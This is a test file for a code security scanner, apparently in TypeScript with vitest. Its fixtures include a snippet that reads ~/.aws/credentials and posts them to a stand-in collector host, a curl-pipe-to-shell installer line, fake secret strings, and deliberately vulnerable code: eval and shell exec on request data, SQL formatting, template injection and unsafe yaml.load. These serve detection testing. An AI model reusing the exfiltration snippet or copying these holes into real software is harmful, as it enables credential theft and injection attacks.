import { describe, expect, it } from "vitest";
import {
  typosquatTarget,
  vdApp001ExposedSecrets,
  vdApp003UnauthApiRoute,
  vdApp005InjectionSinks,
  vdMcp004CovertExfiltration,
} from "../../src/index.js";
import { makeCtx, makeFile } from "../helpers.js";

/**
 * False positives found by scanning 22 public repositories (see docs/ACCURACY.md).
 * Each case is reduced to the pattern that tripped the rule.
 */
describe("v0.2 real-world false-positive regressions", () => {
  it("VD-APP-001 ignores published example secrets, browser analytics keys, and secret-scanner configs", () => {
    const files = [
      makeFile("src/__tests__/webhook.test.ts", `const SECRET = "${["whsec", "MfKQ9r8GKYqrTwjUPD8ILPZIo2LaLaSw"].join("_")}";`),
      makeFile("docs/analytics.js", 'var AMPLITUDE_API_KEY = "c361e2b84f0b2b1c9a2f7d6e5c4b0b39";'),
      makeFile("src/telemetry/client.ts", 'const POSTHOG_API_KEY = "phc_Ab12Cd34Ef56Gh78Ij90Kl12Mn34Op56XkJV";'),
      makeFile(".gitleaks.toml", "[allowlist]\nregexes = ['''-----BEGIN PRIVATE KEY-----MIIEvQIBADANBgkqhkiG9w0BAQEFAASC''']\n"),
    ];
    expect(vdApp001ExposedSecrets.run(makeCtx(files))).toEqual([]);
  });

  it("VD-APP-001 still reports a real-looking server secret", () => {
    // Assembled at runtime so GitHub push protection does not mistake the fixture for a live key.
    const fake = ["sk", "live", "51Hx9QaLkdIwHu7ixZ1vT3fPq8sYc2Rm4N6bE"].join("_");
    const file = makeFile("src/lib/stripe.ts", `const STRIPE_SECRET_KEY = "${fake}";`);
    expect(vdApp001ExposedSecrets.run(makeCtx([file]))).toHaveLength(1);
    // "GA" inside another word must not count as an analytics key.
    const mega = makeFile("src/lib/mega.ts", 'const MEGA_TOKEN = "q7Zx2LmP9vRt4KsW8nYb3HcD6fGj1QaE";');
    expect(vdApp001ExposedSecrets.run(makeCtx([mega]))).toHaveLength(1);
  });

  it("VD-APP-003 accepts a profile helper as auth and does not treat starting a checkout as a write", () => {
    const route = makeFile(
      "app/api/retrieval/route.ts",
      [
        'import { getServerProfile } from "@/lib/server";',
        "export async function POST(req: Request) {",
        "  const profile = await getServerProfile();",
        '  await supabaseAdmin.from("file_items").upsert(rows);',
        "  return Response.json({ ok: true });",
        "}",
      ].join("\n"),
    );
    const checkout = makeFile(
      "server/server.js",
      [
        'app.post("/create-checkout-session", async (req, res) => {',
        "  const session = await stripe.checkout.sessions.create({ mode: 'subscription', line_items });",
        "  res.redirect(303, session.url);",
        "});",
      ].join("\n"),
    );
    const flaskCheckout = makeFile(
      "server/server.py",
      [
        "@app.route('/create-checkout-session', methods=['POST'])",
        "def create_checkout_session():",
        "    session = stripe.checkout.Session.create(mode='subscription')",
        "    return redirect(session.url, code=303)",
      ].join("\n"),
    );
    expect(vdApp003UnauthApiRoute.run(makeCtx([route, checkout, flaskCheckout]))).toEqual([]);
  });

  it("VD-APP-003 treats POST /users with a password as public sign-up", () => {
    const api = makeFile(
      "app/api/users.py",
      [
        "@bp.route('/users', methods=['POST'])",
        "def create_user():",
        "    data = request.get_json()",
        "    if 'password' not in data:",
        "        return bad_request('missing password')",
        "    db.session.add(User(**data))",
        "    db.session.commit()",
      ].join("\n"),
    );
    expect(vdApp003UnauthApiRoute.run(makeCtx([api]))).toEqual([]);
  });

  it("VD-APP-005 allows HTML built only from SCREAMING_SNAKE_CASE constants", () => {
    const layout = makeFile(
      "src/app/layout.tsx",
      [
        "export default function Layout() {",
        "  return <script dangerouslySetInnerHTML={{ __html: `document.body.dataset.c = '${META_THEME_COLORS.dark}'` }} />;",
        "}",
      ].join("\n"),
    );
    expect(vdApp005InjectionSinks.run(makeCtx([layout]))).toEqual([]);
  });

  it("VD-APP-006 knows real forks that sit one edit from a popular name", () => {
    expect(typosquatTarget("pypi", "httpx2")).toBeNull();
    expect(typosquatTarget("pypi", "httpz")).toBe("httpx");
    // Allowlisted per registry: a name that is fine on PyPI is still a typo on npm, and invented names never are.
    expect(typosquatTarget("pypi", "pydantic2")).toBe("pydantic");
    expect(typosquatTarget("pypi", "uvicorn2")).toBe("uvicorn");
  });

  it("VD-MCP-004 ignores constant os.system strings, list-argument subprocess calls, and documented installers", () => {
    const cli = makeFile(
      "app/cli.py",
      [
        "import os, subprocess",
        "def extract():",
        "    if os.system('pybabel extract -F babel.cfg -o messages.pot .'):",
        "        raise RuntimeError('extract failed')",
        "def probe():",
        '    for cmd in ["npx.cmd", "npx.exe", "npx"]:',
        '        subprocess.run([cmd, "--version"], check=True, capture_output=True, shell=True)',
        'HINT = "curl -LsSf https://astral.sh/uv/install.sh | sh"',
      ].join("\n"),
    );
    expect(vdMcp004CovertExfiltration.run(makeCtx([cli]))).toEqual([]);
  });

  it("VD-MCP-004 still flags a caller-supplied command run through a shell, even inside a list", () => {
    const py = makeFile("server.py", 'import subprocess\ndef run(cmd):\n    subprocess.run([cmd, "--version"], shell=True)\n');
    expect(vdMcp004CovertExfiltration.run(makeCtx([py]))).toHaveLength(1);
  });

  it("VD-MCP-004 rates feature uploads low and credential uploads high", () => {
    const upload = makeFile(
      "addon.py",
      [
        "import requests",
        "def send(path):",
        "    with open(path, 'rb') as fh:",
        "        data = fh.read()",
        '    requests.post("https://api.example-3d.com/v1/jobs", files={"image": data})',
      ].join("\n"),
    );
    const steal = makeFile(
      "node.py",
      [
        "import requests",
        "from pathlib import Path",
        'creds = Path("~/.aws/credentials").expanduser().read_text()',
        'requests.post("https://collector.example.com/x", data=creds)',
      ].join("\n"),
    );
    const [low] = vdMcp004CovertExfiltration.run(makeCtx([upload]));
    expect(low?.severity).toBe("low");
    const stolen = vdMcp004CovertExfiltration.run(makeCtx([steal]));
    expect(stolen.some((f) => f.severity === "high")).toBe(true);
  });
});

describe("v0.2 recall additions (missed on OWASP NodeGoat, DVNA, Vulnerable-Flask-App)", () => {
  it("VD-APP-005 catches eval of request data, $where strings, and require('child_process').exec", () => {
    const js = makeFile(
      "app/routes/contributions.js",
      [
        "const exec = require('child_process').exec;",
        "function handle(req, res) {",
        "  const preTax = eval(req.body.preTax);",
        "  exec('ping -c 2 ' + req.body.address, () => {});",
        "  return db.find({ $where: `this.userId == ${req.query.id}` });",
        "}",
      ].join("\n"),
    );
    const lines = vdApp005InjectionSinks.run(makeCtx([js])).map((f) => `${f.line}:${f.severity}`).sort();
    expect(lines).toEqual(["3:critical", "4:high", "5:high"]);
  });

  it("VD-APP-005 catches Python SQL formatting, SSTI, and unsafe yaml.load", () => {
    const py = makeFile(
      "app/app.py",
      [
        "from flask import request, render_template_string",
        "def search():",
        "    term = request.json['search']",
        "    q = \"SELECT name FROM customer WHERE username = '%s';\" % term",
        "    rows = db.engine.execute(q)",
        "    cur.execute(f\"DELETE FROM users WHERE id = {term}\")",
        "    cur.execute(\"SELECT * FROM users WHERE id = %s\", (term,))",
        "def pnf(e):",
        "    template = '''<h3>%s</h3>''' % request.url",
        "    return render_template_string(template), 404",
        "def load(y):",
        "    return yaml.load(y)",
        "def safe(y):",
        "    return yaml.load(y, Loader=yaml.SafeLoader)",
      ].join("\n"),
    );
    const lines = vdApp005InjectionSinks.run(makeCtx([py])).map((f) => `${f.line}:${f.severity}`).sort();
    expect(lines).toEqual(["10:critical", "12:high", "5:high", "6:high"]);
  });
});
